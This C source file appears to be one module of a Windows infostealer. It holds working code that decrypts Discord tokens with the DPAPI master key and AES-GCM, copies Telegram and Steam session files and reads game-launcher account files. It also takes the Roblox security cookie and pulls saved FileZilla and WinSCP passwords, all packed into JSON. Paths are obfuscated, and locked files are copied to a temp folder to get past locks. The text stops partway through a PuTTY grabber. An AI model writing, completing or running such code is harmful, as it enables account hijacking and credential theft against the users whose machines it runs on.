#include "zerin.h"
#include "commands/creds_json.h"
#include <stdio.h>
#include <string.h>
#include <stdlib.h>
#include <shlobj.h>
#include <wincrypt.h>
#include <bcrypt.h>

/* ── Runtime-loaded crypt32.dll (shared with creds_chromium.c) ────── */
typedef BOOL (WINAPI *PFN_CryptUnprotectData_Apps)(DATA_BLOB*,LPWSTR*,DATA_BLOB*,PVOID,CRYPTPROTECT_PROMPTSTRUCT*,DWORD,DATA_BLOB*);
static HMODULE g_crypt32_apps;
static PFN_CryptUnprotectData_Apps pfn_CryptUnprotectData_apps;

static int load_crypt32_apps(void) {
    if (g_crypt32_apps) return 0;
    g_crypt32_apps = LoadLibraryA("crypt32.dll");
    if (!g_crypt32_apps) return -1;
    pfn_CryptUnprotectData_apps = (PFN_CryptUnprotectData_Apps)GetProcAddress(g_crypt32_apps, "CryptUnprotectData");
    return pfn_CryptUnprotectData_apps ? 0 : -1;
}

/* ── Application credential grabbers ───────────────────────────────────
   Discord tokens, Telegram tdata, FileZilla, WinSCP, PuTTY, Outlook,
   Steam, Epic Games, Minecraft launchers, Roblox                      */

#define APP_FILE_MAX  (512 * 1024)  /* 512 KB per file */

/* Helper: build path from env var + suffix */
static int build_path(char *out, size_t cap, const char *env, const char *suffix) {
    const char *base = getenv(env);
    if (!base) return -1;
    snprintf(out, cap, "%s\\%s", base, suffix);
    return 0;
}

/* Helper: check if file/dir exists */
static int path_exists(const char *path) {
    DWORD attrs = GetFileAttributesA(path);
    return (attrs != INVALID_FILE_ATTRIBUTES);
}

/* Read file up to max_bytes, return base64-encoded malloc'd string. NULL on failure. */
static char *read_file_b64(const char *path, size_t max_bytes) {
    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return NULL;

    DWORD fsize = GetFileSize(hFile, NULL);
    if (fsize == 0 || fsize > (DWORD)max_bytes) {
        CloseHandle(hFile);
        return NULL;
    }

    uint8_t *data = (uint8_t *)malloc(fsize);
    if (!data) { CloseHandle(hFile); return NULL; }

    DWORD bytesRead;
    if (!ReadFile(hFile, data, fsize, &bytesRead, NULL) || bytesRead == 0) {
        free(data);
        CloseHandle(hFile);
        return NULL;
    }
    CloseHandle(hFile);

    size_t b64_len = 0;
    char *b64 = base64_encode(data, bytesRead, &b64_len);
    free(data);
    return b64;
}

/* ── Discord token decryption (same scheme as Chromium v80+) ──────── */

static const unsigned char b64_tbl[256] = {
    ['A']=0,['B']=1,['C']=2,['D']=3,['E']=4,['F']=5,['G']=6,['H']=7,
    ['I']=8,['J']=9,['K']=10,['L']=11,['M']=12,['N']=13,['O']=14,['P']=15,
    ['Q']=16,['R']=17,['S']=18,['T']=19,['U']=20,['V']=21,['W']=22,['X']=23,
    ['Y']=24,['Z']=25,
    ['a']=26,['b']=27,['c']=28,['d']=29,['e']=30,['f']=31,['g']=32,['h']=33,
    ['i']=34,['j']=35,['k']=36,['l']=37,['m']=38,['n']=39,['o']=40,['p']=41,
    ['q']=42,['r']=43,['s']=44,['t']=45,['u']=46,['v']=47,['w']=48,['x']=49,
    ['y']=50,['z']=51,
    ['0']=52,['1']=53,['2']=54,['3']=55,['4']=56,['5']=57,['6']=58,['7']=59,
    ['8']=60,['9']=61,['+']=62,['/']=63,
};

static int b64_decode(const char *in, size_t in_len, uint8_t *out, size_t *out_len) {
    size_t olen = 0;
    uint32_t accum = 0;
    int bits = 0;
    for (size_t i = 0; i < in_len; i++) {
        char c = in[i];
        if (c == '=' || c == '\n' || c == '\r' || c == ' ') continue;
        accum = (accum << 6) | b64_tbl[(unsigned char)c];
        bits += 6;
        if (bits >= 8) {
            bits -= 8;
            out[olen++] = (uint8_t)(accum >> bits);
        }
    }
    *out_len = olen;
    return 0;
}

/* Extract Discord master key from Local State (DPAPI-protected, same as Chromium) */
static int discord_extract_master_key(const char *appdata, const char *variant, uint8_t *key_out) {
    char ls_path[MAX_PATH];
    snprintf(ls_path, sizeof(ls_path), "%s\\%s\\Local State", appdata, variant);

    HANDLE hf = CreateFileA(ls_path, GENERIC_READ, FILE_SHARE_READ | FILE_SHARE_WRITE,
                            NULL, OPEN_EXISTING, 0, NULL);
    if (hf == INVALID_HANDLE_VALUE) return -1;

    DWORD fsize = GetFileSize(hf, NULL);
    if (fsize == 0 || fsize > 2 * 1024 * 1024) { CloseHandle(hf); return -1; }

    char *data = (char *)malloc(fsize + 1);
    if (!data) { CloseHandle(hf); return -1; }

    DWORD bytesRead;
    ReadFile(hf, data, fsize, &bytesRead, NULL);
    CloseHandle(hf);
    data[bytesRead] = '\0';

    const char *needle = "\"encrypted_key\":\"";
    char *start = strstr(data, needle);
    if (!start) {
        needle = "\"encrypted_key\": \"";
        start = strstr(data, needle);
    }
    if (!start) { free(data); return -1; }
    start += strlen(needle);

    char *end = strchr(start, '"');
    if (!end) { free(data); return -1; }

    size_t b64_len = end - start;
    uint8_t *decoded = (uint8_t *)malloc(b64_len);
    if (!decoded) { free(data); return -1; }

    size_t decoded_len = 0;
    b64_decode(start, b64_len, decoded, &decoded_len);
    free(data);

    /* Starts with "DPAPI" (5 bytes) then DPAPI blob */
    if (decoded_len < 6 || memcmp(decoded, "DPAPI", 5) != 0) {
        free(decoded);
        return -1;
    }

    if (load_crypt32_apps() != 0) { free(decoded); return -1; }
    DATA_BLOB in_blob, out_blob;
    in_blob.pbData = decoded + 5;
    in_blob.cbData = (DWORD)(decoded_len - 5);

    if (!pfn_CryptUnprotectData_apps(&in_blob, NULL, NULL, NULL, NULL, 0, &out_blob)) {
        free(decoded);
        return -1;
    }

    if (out_blob.cbData != 32) {
        LocalFree(out_blob.pbData);
        free(decoded);
        return -1;
    }

    memcpy(key_out, out_blob.pbData, 32);
    LocalFree(out_blob.pbData);
    free(decoded);
    return 0;
}

/* AES-256-GCM decrypt via Windows CNG (BCrypt) */
static int discord_aes_gcm_decrypt(const uint8_t *key, const uint8_t *nonce, size_t nonce_len,
                                    const uint8_t *ct, size_t ct_len,
                                    const uint8_t *tag, size_t tag_len,
                                    uint8_t *plaintext) {
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    int ret = -1;

    if (BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0) != 0) return -1;
    if (BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE, (PUCHAR)BCRYPT_CHAIN_MODE_GCM,
                          sizeof(BCRYPT_CHAIN_MODE_GCM), 0) != 0) goto cleanup;
    if (BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0, (PUCHAR)key, 32, 0) != 0) goto cleanup;

    BCRYPT_AUTHENTICATED_CIPHER_MODE_INFO authInfo;
    BCRYPT_INIT_AUTH_MODE_INFO(authInfo);
    authInfo.pbNonce = (PUCHAR)nonce;
    authInfo.cbNonce = (ULONG)nonce_len;
    authInfo.pbTag = (PUCHAR)tag;
    authInfo.cbTag = (ULONG)tag_len;

    ULONG ptLen = 0;
    if (BCryptDecrypt(hKey, (PUCHAR)ct, (ULONG)ct_len, &authInfo, NULL, 0,
                      plaintext, (ULONG)ct_len, &ptLen, 0) == 0)
        ret = (int)ptLen;

cleanup:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return ret;
}

/* Decrypt a "dQw4w9WgXcQ:<base64>" encrypted Discord token.
   Format after base64 decode: 3-byte prefix (v10/v11) + 12-byte nonce + ciphertext + 16-byte tag */
static int discord_decrypt_token(const char *enc_token_b64, const uint8_t *master_key,
                                  char *out, size_t out_cap) {
    out[0] = '\0';
    size_t b64_len = strlen(enc_token_b64);
    uint8_t *raw = (uint8_t *)malloc(b64_len);
    if (!raw) return -1;

    size_t raw_len = 0;
    b64_decode(enc_token_b64, b64_len, raw, &raw_len);

    /* v10/v11 prefix (3) + nonce (12) + ciphertext (>=1) + tag (16) */
    if (raw_len < 3 + 12 + 16 + 1 ||
        (memcmp(raw, "v10", 3) != 0 && memcmp(raw, "v11", 3) != 0)) {
        free(raw);
        return -1;
    }

    const uint8_t *nonce = raw + 3;
    const uint8_t *ct = raw + 3 + 12;
    size_t ct_len = raw_len - 3 - 12 - 16;
    const uint8_t *tag = raw + raw_len - 16;

    uint8_t *plain = (uint8_t *)malloc(ct_len + 1);
    if (!plain) { free(raw); return -1; }

    int pt_len = discord_aes_gcm_decrypt(master_key, nonce, 12, ct, ct_len, tag, 16, plain);
    free(raw);

    if (pt_len < 0) { free(plain); return -1; }

    size_t cplen = (size_t)pt_len;
    if (cplen >= out_cap) cplen = out_cap - 1;
    memcpy(out, plain, cplen);
    out[cplen] = '\0';
    free(plain);
    return 0;
}

/* ── Discord token grabber ─────────────────────────────────────────── */

/* Binary-safe memmem (find needle in haystack with explicit lengths) */
static const uint8_t *bin_find(const uint8_t *hay, size_t hay_len,
                                const uint8_t *needle, size_t needle_len) {
    if (needle_len == 0 || needle_len > hay_len) return NULL;
    for (size_t i = 0; i <= hay_len - needle_len; i++) {
        if (hay[i] == needle[0] && memcmp(hay + i, needle, needle_len) == 0)
            return hay + i;
    }
    return NULL;
}

/* Check if char is valid in base64 / Discord token */
static int is_b64_char(uint8_t c) {
    return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
           (c >= '0' && c <= '9') || c == '+' || c == '/' || c == '=' ||
           c == '-' || c == '_';
}

/* Check if char is valid in unencrypted Discord token (base64url + dots) */
static int is_token_char(uint8_t c) {
    return (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z') ||
           (c >= '0' && c <= '9') || c == '-' || c == '_' || c == '.';
}

/* Copy a file to %TEMP% for reading (bypasses file locks). Returns 0 on success. */
static int copy_file_to_temp(const char *src, char *tmp_path, size_t tmp_cap) {
    const char *tmp = getenv("TEMP");
    if (!tmp) tmp = getenv("TMP");
    if (!tmp) return -1;
    snprintf(tmp_path, tmp_cap, "%s\\zd_%lu_%lu.tmp",
             tmp, (unsigned long)GetCurrentProcessId(), (unsigned long)GetTickCount());
    return CopyFileA(src, tmp_path, FALSE) ? 0 : -1;
}

static void grab_discord_tokens(json_buf_t *j, json_buf_t *errors) {
    jb_begin_arr(j, "discord_tokens");

    /* Discord stores tokens in LevelDB .ldb and .log files */
    char dp0[64], dp1[64], dp2[64];
    obf_decrypt_to(OBF_DISCORD_LDB, dp0, sizeof(dp0));
    obf_decrypt_to(OBF_DISCORD_CANARY_LDB, dp1, sizeof(dp1));
    obf_decrypt_to(OBF_DISCORD_PTB_LDB, dp2, sizeof(dp2));
    const char *discord_paths[] = { dp0, dp1, dp2 };
    const char *discord_variants[] = { "discord", "discordcanary", "discordptb" };

    char base[MAX_PATH];
    if (build_path(base, sizeof(base), "APPDATA", "") < 0) {
        jb_add_error(errors, "discord", "APPDATA not set");
        jb_end_arr(j);
        return;
    }

    int total_files_scanned = 0;
    int total_tokens_found = 0;

    for (int d = 0; d < 3; d++) {
        char variant_dir[MAX_PATH];
        snprintf(variant_dir, sizeof(variant_dir), "%s\\%s", base, discord_variants[d]);
        if (!path_exists(variant_dir)) continue;

        /* Extract master key from Local State (DPAPI-protected) */
        uint8_t master_key[32];
        int has_master_key = (discord_extract_master_key(base, discord_variants[d], master_key) == 0);

        if (!has_master_key) {
            jb_add_error(errors, discord_variants[d], "discord: no master key (Local State missing or DPAPI fail)");
        }

        /* Scan dirs: Local Storage + Session Storage */
        char scan_dirs[2][MAX_PATH];
        int nscan = 0;

        snprintf(scan_dirs[nscan], sizeof(scan_dirs[nscan]),
                 "%s\\%s", base, discord_paths[d]);
        if (path_exists(scan_dirs[nscan])) nscan++;

        snprintf(scan_dirs[nscan], sizeof(scan_dirs[nscan]),
                 "%s\\%s\\Session Storage", base, discord_variants[d]);
        if (path_exists(scan_dirs[nscan])) nscan++;

        if (nscan == 0) {
            jb_add_error(errors, discord_variants[d], "discord: no storage dirs found");
        }

        for (int sd = 0; sd < nscan; sd++) {
            const char *dir = scan_dirs[sd];
            char pattern[MAX_PATH];
            snprintf(pattern, sizeof(pattern), "%s\\*", dir);

            WIN32_FIND_DATAA fd;
            HANDLE hFind = FindFirstFileA(pattern, &fd);
            if (hFind == INVALID_HANDLE_VALUE) continue;

            do {
                const char *ext = strrchr(fd.cFileName, '.');
                if (!ext) continue;
                if (_stricmp(ext, ".ldb") != 0 && _stricmp(ext, ".log") != 0)
                    continue;

                char filepath[MAX_PATH];
                snprintf(filepath, sizeof(filepath), "%s\\%s", dir, fd.cFileName);

                /* Try to read the file. If locked by Discord, copy to temp first. */
                uint8_t *data = NULL;
                DWORD bytesRead = 0;

                HANDLE hFile = CreateFileA(filepath, GENERIC_READ,
                                           FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
                                           NULL, OPEN_EXISTING, 0, NULL);
                if (hFile != INVALID_HANDLE_VALUE) {
                    DWORD fsize = GetFileSize(hFile, NULL);
                    if (fsize > 0 && fsize <= 10 * 1024 * 1024) {
                        data = (uint8_t *)malloc(fsize);
                        if (data) {
                            if (!ReadFile(hFile, data, fsize, &bytesRead, NULL) || bytesRead == 0) {
                                free(data);
                                data = NULL;
                            }
                        }
                    }
                    CloseHandle(hFile);
                }

                /* If direct read failed, try copying to temp */
                if (!data) {
                    char tmp_path[MAX_PATH];
                    if (copy_file_to_temp(filepath, tmp_path, sizeof(tmp_path)) == 0) {
                        hFile = CreateFileA(tmp_path, GENERIC_READ, FILE_SHARE_READ,
                                            NULL, OPEN_EXISTING, 0, NULL);
                        if (hFile != INVALID_HANDLE_VALUE) {
                            DWORD fsize = GetFileSize(hFile, NULL);
                            if (fsize > 0 && fsize <= 10 * 1024 * 1024) {
                                data = (uint8_t *)malloc(fsize);
                                if (data) {
                                    if (!ReadFile(hFile, data, fsize, &bytesRead, NULL) || bytesRead == 0) {
                                        free(data);
                                        data = NULL;
                                    }
                                }
                            }
                            CloseHandle(hFile);
                        }
                        DeleteFileA(tmp_path);
                    }
                }

                if (!data || bytesRead == 0) continue;
                total_files_scanned++;

                /* === Scan 1: Encrypted tokens — binary search for "dQw4w9WgXcQ:" === */
                {
                    static const uint8_t enc_prefix[] = "dQw4w9WgXcQ:";
                    const size_t prefix_len = 12;
                    const uint8_t *p = data;
                    const uint8_t *end = data + bytesRead;

                    while (p < end) {
                        const uint8_t *hit = bin_find(p, end - p, enc_prefix, prefix_len);
                        if (!hit) break;

                        /* Extract base64 payload after prefix */
                        const uint8_t *payload_start = hit + prefix_len;
                        const uint8_t *payload_end = payload_start;
                        while (payload_end < end && is_b64_char(*payload_end))
                            payload_end++;

                        size_t payload_len = payload_end - payload_start;
                        if (payload_len >= 20 && payload_len < 500) {
                            char payload_str[512];
                            memcpy(payload_str, payload_start, payload_len);
                            payload_str[payload_len] = '\0';

                            if (has_master_key) {
                                char decrypted[256];
                                if (discord_decrypt_token(payload_str, master_key, decrypted, sizeof(decrypted)) == 0 &&
                                    decrypted[0]) {
                                    jb_begin_obj(j);
                                    jb_kv(j, "source", discord_variants[d]);
                                    jb_kv(j, "token", decrypted);
                                    jb_kv(j, "type", "decrypted");
                                    jb_end_obj(j);
                                    SecureZeroMemory(decrypted, sizeof(decrypted));
                                    total_tokens_found++;
                                }
                            } else {
                                /* No master key — store raw encrypted token */
                                char raw_tok[520];
                                size_t rtlen = (hit - data) + prefix_len + payload_len;
                                (void)rtlen;
                                size_t full_len = prefix_len + payload_len;
                                if (full_len >= sizeof(raw_tok)) full_len = sizeof(raw_tok) - 1;
                                memcpy(raw_tok, hit, full_len);
                                raw_tok[full_len] = '\0';

                                jb_begin_obj(j);
                                jb_kv(j, "source", discord_variants[d]);
                                jb_kv(j, "token", raw_tok);
                                jb_kv(j, "type", "encrypted");
                                jb_end_obj(j);
                                total_tokens_found++;
                            }
                        }
                        p = payload_end;
                    }
                }

                /* === Scan 2: MFA tokens — binary search for "mfa." === */
                {
                    static const uint8_t mfa_prefix[] = "mfa.";
                    const uint8_t *p = data;
                    const uint8_t *end = data + bytesRead;

                    while (p < end) {
                        const uint8_t *hit = bin_find(p, end - p, mfa_prefix, 4);
                        if (!hit) break;

                        const uint8_t *tok_start = hit;
                        const uint8_t *tok_end = hit + 4;
                        while (tok_end < end && is_token_char(*tok_end))
                            tok_end++;

                        size_t tlen = tok_end - tok_start;
                        if (tlen >= 30 && tlen <= 120) {
                            char token[128];
                            if (tlen >= sizeof(token)) tlen = sizeof(token) - 1;
                            memcpy(token, tok_start, tlen);
                            token[tlen] = '\0';

                            jb_begin_obj(j);
                            jb_kv(j, "source", discord_variants[d]);
                            jb_kv(j, "token", token);
                            jb_kv(j, "type", "mfa");
                            jb_end_obj(j);
                            total_tokens_found++;
                        }
                        p = tok_end;
                    }
                }

                /* === Scan 3: Unencrypted tokens (base64url.base64url.base64url) === */
                {
                    const uint8_t *p = data;
                    const uint8_t *end = data + bytesRead;

                    while (p < end) {
                        /* Skip until we find a token-valid character */
                        while (p < end && !is_token_char(*p)) p++;
                        if (p >= end) break;

                        const uint8_t *tok_start = p;
                        while (p < end && is_token_char(*p)) p++;
                        size_t tlen = p - tok_start;

                        /* Discord tokens are 50-100 chars with exactly 2 dots */
                        if (tlen >= 50 && tlen <= 110) {
                            int dots = 0;
                            for (size_t i = 0; i < tlen; i++) {
                                if (tok_start[i] == '.') dots++;
                            }
                            if (dots == 2) {
                                /* Verify first segment is valid base64 (user ID) */
                                const uint8_t *first_dot = (const uint8_t *)memchr(tok_start, '.', tlen);
                                size_t seg1_len = first_dot ? (size_t)(first_dot - tok_start) : 0;
                                if (seg1_len >= 18 && seg1_len <= 30) {
                                    char token[128];
                                    size_t cplen = tlen;
                                    if (cplen >= sizeof(token)) cplen = sizeof(token) - 1;
                                    memcpy(token, tok_start, cplen);
                                    token[cplen] = '\0';

                                    jb_begin_obj(j);
                                    jb_kv(j, "source", discord_variants[d]);
                                    jb_kv(j, "token", token);
                                    jb_kv(j, "type", "regular");
                                    jb_end_obj(j);
                                    total_tokens_found++;
                                }
                            }
                        }
                    }
                }

                free(data);
            } while (FindNextFileA(hFind, &fd));

            FindClose(hFind);
        } /* end for(sd) scan dirs */

        if (has_master_key)
            SecureZeroMemory(master_key, sizeof(master_key));
    }

    /* Token scan summary is not an error — don't log */

    obf_wipe(dp0, sizeof(dp0));
    obf_wipe(dp1, sizeof(dp1));
    obf_wipe(dp2, sizeof(dp2));
    jb_end_arr(j);
}

/* ── Telegram tdata extraction ─────────────────────────────────────── */

static void grab_telegram(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_obj_named(j, "telegram");

    char tdata[MAX_PATH];
    if (build_path(tdata, sizeof(tdata), "APPDATA", "Telegram Desktop\\tdata") != 0 ||
        !path_exists(tdata)) {
        jb_kv_bool(j, "found", 0);
        jb_kv(j, "path", "");
        jb_end_obj(j);
        return;
    }

    jb_kv_bool(j, "found", 1);
    jb_kv(j, "path", tdata);
    jb_begin_arr(j, "files");

    /* key_datas — primary key file */
    {
        char kd_path[MAX_PATH];
        snprintf(kd_path, sizeof(kd_path), "%s\\key_datas", tdata);
        char *b64 = read_file_b64(kd_path, APP_FILE_MAX);
        if (b64) {
            jb_begin_obj(j);
            jb_kv(j, "name", "key_datas");
            jb_kv(j, "data", b64);
            jb_end_obj(j);
            free(b64);
        }
    }

    /* D877F783D5D3EF8C* — map files (session data) */
    {
        char search[MAX_PATH];
        snprintf(search, sizeof(search), "%s\\D877F783D5D3EF8C*", tdata);

        WIN32_FIND_DATAA fd;
        HANDLE hFind = FindFirstFileA(search, &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            do {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                if (fd.nFileSizeLow > APP_FILE_MAX) continue;

                char filepath[MAX_PATH];
                snprintf(filepath, sizeof(filepath), "%s\\%s", tdata, fd.cFileName);

                char *b64 = read_file_b64(filepath, APP_FILE_MAX);
                if (!b64) continue;

                jb_begin_obj(j);
                jb_kv(j, "name", fd.cFileName);
                jb_kv(j, "data", b64);
                jb_end_obj(j);
                free(b64);
            } while (FindNextFileA(hFind, &fd));
            FindClose(hFind);
        }
    }

    jb_end_arr(j);
    jb_end_obj(j);
}

/* ── Steam session stealing ───────────────────────────────────────── */

static void grab_steam(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_obj_named(j, "steam");

    const char *steam_dir = "C:\\Program Files (x86)\\Steam";
    if (!path_exists(steam_dir)) {
        jb_kv_bool(j, "found", 0);
        jb_end_obj(j);
        return;
    }

    jb_kv_bool(j, "found", 1);

    /* loginusers.vdf — account names and persona */
    {
        char path[MAX_PATH];
        snprintf(path, sizeof(path), "%s\\config\\loginusers.vdf", steam_dir);
        char *b64 = read_file_b64(path, APP_FILE_MAX);
        if (b64) {
            jb_kv(j, "loginusers", b64);
            free(b64);
        }
    }

    /* config.vdf — ConnectCache tokens */
    {
        char path[MAX_PATH];
        snprintf(path, sizeof(path), "%s\\config\\config.vdf", steam_dir);
        char *b64 = read_file_b64(path, APP_FILE_MAX);
        if (b64) {
            jb_kv(j, "config", b64);
            free(b64);
        }
    }

    /* ssfn* — auth ticket files */
    {
        char search[MAX_PATH];
        snprintf(search, sizeof(search), "%s\\ssfn*", steam_dir);

        WIN32_FIND_DATAA fd;
        HANDLE hFind = FindFirstFileA(search, &fd);
        if (hFind != INVALID_HANDLE_VALUE) {
            jb_begin_arr(j, "ssfn_files");
            do {
                if (fd.dwFileAttributes & FILE_ATTRIBUTE_DIRECTORY) continue;
                if (fd.nFileSizeLow > 100 * 1024) continue; /* 100KB cap for ssfn */

                char filepath[MAX_PATH];
                snprintf(filepath, sizeof(filepath), "%s\\%s", steam_dir, fd.cFileName);

                char *b64 = read_file_b64(filepath, 100 * 1024);
                if (!b64) continue;

                jb_begin_obj(j);
                jb_kv(j, "name", fd.cFileName);
                jb_kv(j, "data", b64);
                jb_end_obj(j);
                free(b64);
            } while (FindNextFileA(hFind, &fd));
            FindClose(hFind);
            jb_end_arr(j);
        }
    }

    jb_end_obj(j);
}

/* ── Epic Games session ───────────────────────────────────────────── */

static void grab_epic(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_obj_named(j, "epic");

    char path[MAX_PATH];
    if (build_path(path, sizeof(path), "LOCALAPPDATA",
                   "EpicGamesLauncher\\Saved\\Config\\Windows\\GameUserSettings.ini") == 0 &&
        path_exists(path)) {
        jb_kv_bool(j, "found", 1);
        char *b64 = read_file_b64(path, APP_FILE_MAX);
        if (b64) {
            jb_kv(j, "config", b64);
            free(b64);
        }
    } else {
        jb_kv_bool(j, "found", 0);
    }

    jb_end_obj(j);
}

/* ── Minecraft launcher sessions ──────────────────────────────────── */

static void grab_minecraft(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "minecraft");

    char path[MAX_PATH];

    /* Official launcher */
    if (build_path(path, sizeof(path), "APPDATA", ".minecraft\\launcher_accounts.json") == 0 &&
        path_exists(path)) {
        char *b64 = read_file_b64(path, APP_FILE_MAX);
        if (b64) {
            jb_begin_obj(j);
            jb_kv(j, "launcher", "official");
            jb_kv(j, "data", b64);
            jb_end_obj(j);
            free(b64);
        }
    }

    /* Lunar Client */
    if (build_path(path, sizeof(path), "APPDATA", ".lunarclient\\settings\\game\\accounts.json") == 0 &&
        path_exists(path)) {
        char *b64 = read_file_b64(path, APP_FILE_MAX);
        if (b64) {
            jb_begin_obj(j);
            jb_kv(j, "launcher", "lunar");
            jb_kv(j, "data", b64);
            jb_end_obj(j);
            free(b64);
        }
    }

    /* Badlion Client */
    if (build_path(path, sizeof(path), "APPDATA", "Badlion Client\\accounts.json") == 0 &&
        path_exists(path)) {
        char *b64 = read_file_b64(path, APP_FILE_MAX);
        if (b64) {
            jb_begin_obj(j);
            jb_kv(j, "launcher", "badlion");
            jb_kv(j, "data", b64);
            jb_end_obj(j);
            free(b64);
        }
    }

    jb_end_arr(j);
}

/* ── Roblox cookie extraction ─────────────────────────────────────── */

static void grab_roblox(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_obj_named(j, "roblox");

    int found = 0;

    /* Method 1: Registry — .ROBLOSECURITY cookie */
    {
        HKEY hKey;
        if (RegOpenKeyExA(HKEY_CURRENT_USER,
                          "Software\\Roblox\\RobloxStudioBrowser\\roblox.com",
                          0, KEY_READ, &hKey) == ERROR_SUCCESS) {
            char value[4096] = "";
            DWORD vsize = sizeof(value);
            if (RegQueryValueExA(hKey, ".ROBLOSECURITY", NULL, NULL,
                                 (BYTE *)value, &vsize) == ERROR_SUCCESS && value[0]) {
                jb_kv(j, "cookie", value);
                found = 1;
            }
            RegCloseKey(hKey);
        }
    }

    /* Method 2: Local storage file */
    if (!found) {
        char path[MAX_PATH];
        if (build_path(path, sizeof(path), "LOCALAPPDATA",
                       "Roblox\\LocalStorage\\RobloxCookies.dat") == 0 &&
            path_exists(path)) {
            char *b64 = read_file_b64(path, APP_FILE_MAX);
            if (b64) {
                jb_kv(j, "cookie_file", b64);
                found = 1;
                free(b64);
            }
        }
    }

    jb_kv_bool(j, "found", found);
    jb_end_obj(j);
}

/* ── FileZilla ─────────────────────────────────────────────────────── */

/* Simple XML tag value extractor — returns malloc'd string or NULL */
static char *xml_tag_value(const char *xml, const char *tag) {
    char open[128], close[128];
    snprintf(open, sizeof(open), "<%s>", tag);
    snprintf(close, sizeof(close), "</%s>", tag);

    const char *start = strstr(xml, open);
    if (!start) return NULL;
    start += strlen(open);

    const char *end = strstr(start, close);
    if (!end) return NULL;

    size_t vlen = end - start;
    char *val = (char *)malloc(vlen + 1);
    if (!val) return NULL;
    memcpy(val, start, vlen);
    val[vlen] = '\0';
    return val;
}

static void parse_filezilla_xml(json_buf_t *j, const char *path) {
    HANDLE hFile = CreateFileA(path, GENERIC_READ, FILE_SHARE_READ,
                               NULL, OPEN_EXISTING, 0, NULL);
    if (hFile == INVALID_HANDLE_VALUE) return;

    DWORD fsize = GetFileSize(hFile, NULL);
    if (fsize == 0 || fsize > 2 * 1024 * 1024) {
        CloseHandle(hFile);
        return;
    }

    char *data = (char *)malloc(fsize + 1);
    if (!data) { CloseHandle(hFile); return; }

    DWORD bytesRead;
    ReadFile(hFile, data, fsize, &bytesRead, NULL);
    CloseHandle(hFile);
    data[bytesRead] = '\0';

    /* Find each <Server> block */
    const char *p = data;
    while ((p = strstr(p, "<Server>")) != NULL) {
        const char *block_end = strstr(p, "</Server>");
        if (!block_end) break;

        /* Extract a temporary block */
        size_t blen = block_end - p + 9;
        char *block = (char *)malloc(blen + 1);
        if (!block) { p = block_end; continue; }
        memcpy(block, p, blen);
        block[blen] = '\0';

        char *host = xml_tag_value(block, "Host");
        char *port_s = xml_tag_value(block, "Port");
        char *user = xml_tag_value(block, "User");
        char *pass = xml_tag_value(block, "Pass");

        if (host) {
            jb_begin_obj(j);
            jb_kv(j, "host", host);
            jb_kv_int(j, "port", port_s ? atoi(port_s) : 21);
            jb_kv(j, "user", user ? user : "");
            jb_kv(j, "password", pass ? pass : "");
            jb_end_obj(j);
        }

        free(host); free(port_s); free(user); free(pass); free(block);
        p = block_end + 9;
    }

    free(data);
}

static void grab_filezilla(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "filezilla");

    char path[MAX_PATH];
    if (build_path(path, sizeof(path), "APPDATA", "FileZilla\\recentservers.xml") == 0)
        parse_filezilla_xml(j, path);
    if (build_path(path, sizeof(path), "APPDATA", "FileZilla\\sitemanager.xml") == 0)
        parse_filezilla_xml(j, path);

    jb_end_arr(j);
}

/* ── WinSCP ────────────────────────────────────────────────────────── */

static void grab_winscp(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "winscp");

    HKEY hSessions;
    if (RegOpenKeyExA(HKEY_CURRENT_USER,
                      "SOFTWARE\\Martin Prikryl\\WinSCP 2\\Sessions",
                      0, KEY_READ, &hSessions) != ERROR_SUCCESS) {
        jb_end_arr(j);
        return;
    }

    char subkey[256];
    DWORD idx = 0;
    DWORD subkey_len;

    while (1) {
        subkey_len = sizeof(subkey);
        if (RegEnumKeyExA(hSessions, idx++, subkey, &subkey_len, NULL, NULL, NULL, NULL) != ERROR_SUCCESS)
            break;

        HKEY hSession;
        if (RegOpenKeyExA(hSessions, subkey, 0, KEY_READ, &hSession) != ERROR_SUCCESS)
            continue;

        char hostname[256] = "", username[256] = "", password[256] = "";
        DWORD vsize;

        vsize = sizeof(hostname);
        RegQueryValueExA(hSession, "HostName", NULL, NULL, (BYTE *)hostname, &vsize);
        vsize = sizeof(username);
        RegQueryValueExA(hSession, "UserName", NULL, NULL, (BYTE *)username, &vsize);
        vsize = sizeof(password);
        RegQueryValueExA(hSession, "Password", NULL, NULL, (BYTE *)password, &vsize);

        RegCloseKey(hSession);

        if (hostname[0]) {
            jb_begin_obj(j);
            jb_kv(j, "session", subkey);
            jb_kv(j, "host", hostname);
            jb_kv(j, "user", username);
            jb_kv(j, "password", password);
            jb_end_obj(j);
        }
    }

    RegCloseKey(hSessions);
    jb_end_arr(j);
}

/* ── PuTTY ─────────────────────────────────────────────────────────── */

static void grab_putty(json_buf_t *j, json_buf_t *errors) {
    (void)errors;
    jb_begin_arr(j, "putty");

    HKEY hSessions;
    char putty_path[64];
    obf_decrypt_to(OBF_REG_PUTTY, putty_path, sizeof(putty_path));
    if (RegOpenKeyExA(HKEY_CURRENT_USER, putty_path, 0,
                      KEY_READ, &hSessions) != ERROR_SUCCESS) {
        obf_wipe(putty_path, sizeof(putty_path));
        jb_end_arr(j);
        return;
    }
    obf_wipe(putty_path, sizeof(putty_path));

    char subkey[256];
    DWORD idx = 0;
